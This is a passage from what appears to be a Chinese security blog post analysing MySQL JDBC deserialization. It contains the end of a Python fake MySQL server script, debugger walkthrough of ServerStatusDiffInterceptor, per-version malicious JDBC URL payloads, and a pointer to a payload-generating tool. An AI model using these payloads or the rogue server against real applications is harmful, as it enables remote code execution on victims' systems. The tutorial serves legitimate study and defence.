                payload = '01000001031b00000203646566000000054c6576656c000c210015000000fd01001f00001a0000030364656600000004436f6465000c3f000400000003a1000000001d00000403646566000000074d657373616765000c210000060000fd01001f00006d000005044e6f74650431313035625175657279202753484f572053455353494f4e20535441545553272072657772697474656e20746f202773656c6563742069642c6f626a2066726f6d2063657368692e6f626a73272062792061207175657279207265777269746520706c7567696e07000006fe000002000000'
                send_data(conn, payload)
            break

if __name__ == "__main__":
    HOST = "0.0.0.0"
    PORT = 3306
    #建立一个ipv4，TCP的socket连接
    sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    #当socket关闭后，本地端用于该socket的端口号立刻就可以被重用.为了实验的时候不用等待很长时间
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    #绑定IP与端口
    sk.bind((HOST,PORT))
    #建立监听
    sk.listen(1)

    print("start fake mysql server listening on {}:{}".format(HOST, PORT))

    run()
```

### 调试分析

在`ServerStatusDiffInterceptor#populateMapWithSessionStatusValues`方法处下一个断点，进行分析调式

在`ServerStatusDiffInterceptor#populateMapWithSessionStatusValues`调用`ResultSetUtil#resultSetToMap`前，会发送`SHOW SESSION STATUS`数据包。就是在这里发送数据包时，如果没有`show warings`数据包的响应包返回，就不会走到下一步。

![JDBC反序列化-MYSQL](./images/10.webp)

跟进`ResultSetUtil#resultSetToMap`方法内，漏洞的触发点是在第二个`rs#getObject`方法中，第一个`rs#getObject`返回的是NULL，我们跟进分析

![JDBC反序列化-MYSQL](./images/11.webp)

进入后，会判断字段是否为二进制类型和BLOB类型，如果符合条件的话，就会从MySQL服务器中获取对应的字节码数据。在第三标记部分中，通过判断头部信息`-84 19`，十六进制对应也就是`AC ED`，判断它是否为Java的序列化数据。还会判断 autoDeserialize 是否为 true。

![JDBC反序列化-MYSQL](./images/12.webp)

这里进入`rs#getObject`方法后，一步一步跟进后，最后走到`objIn.readObject()`反序列化触发点，这里可以看到数据流部分的开头，是`-84 -19`典型的java序列化数据的头部特征，也就是`AC ED`

![JDBC反序列化-MYSQL](./images/13.webp)

执行反序列化的过程中，就会触发反序列化漏洞

![JDBC反序列化-MYSQL](./images/14.webp)

### 不同 MySQL-JDBC-Driver 的 payload

#### 8.x

如该文章demo处

```
"jdbc:mysql://127.0.0.1:3309/test?characterEncoding=UTF-8&serverTimezone=Asia/Shanghai" +
        "&autoDeserialize=true" +
    "&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor";
```

#### 6.x

属性名有所不同，queryInterceptors 换为 statementInterceptors

```
jdbc:mysql://x.x.x.x:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
```

#### >=5.1.11

包名中没有cj

```
jdbc:mysql://xxx.xxx.xxx.xxx:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor
```

#### 5.x <= 5.1.10

同>=5.1.11版本，但需要连接后执行查询操作。

#### 5.1.29 - 5.1.40

```
jdbc:mysql://x.x.x.x:3306/test?detectCustomCollations=true&autoDeserialize=true
```

#### 5.1.28 - 5.1.19

```
jdbc:mysql://127.0.0.1:3306/test?autoDeserialize=true
```

### 工具

MySQL-fake-server，纯 Java 实现的 MySQL Fake Server | 支持 GUI 版和命令行版 | 支持反序列化和文件读取的利用方式 | 支持常见的 GADGET 和自定义 GADGET 数据 | 根据目标环境自动生成匹配的 PAYLOAD | 支持 PGSQL 和 DERBY 的利用，项目地址如下

```
https://github.com/4ra1n/mysql-fake-server
```

启动命令如下，这里使用gui版fake-mysql，启动后可以根据自己的环境输入参数，生成payload

```
java -jar fake-mysql-gui.jar
```

![JDBC反序列化-MYSQL](./images/15.webp)

## 参考链接

参考文章如下，感谢大佬们的帮助

<https://drun1baby.top/2023/01/13/MySQL-jdbc-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90/#0x03-%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90>

<https://xz.aliyun.com/news/7754>

[# JDBC](/tags/JDBC/)

[更新一篇
**Java反序列化Gadget探测**](/2025/07/30/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96Gadget%E6%8E%A2%E6%B5%8B/)
[更早一篇
**XStream反序列化**](/2025/07/23/XStream%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
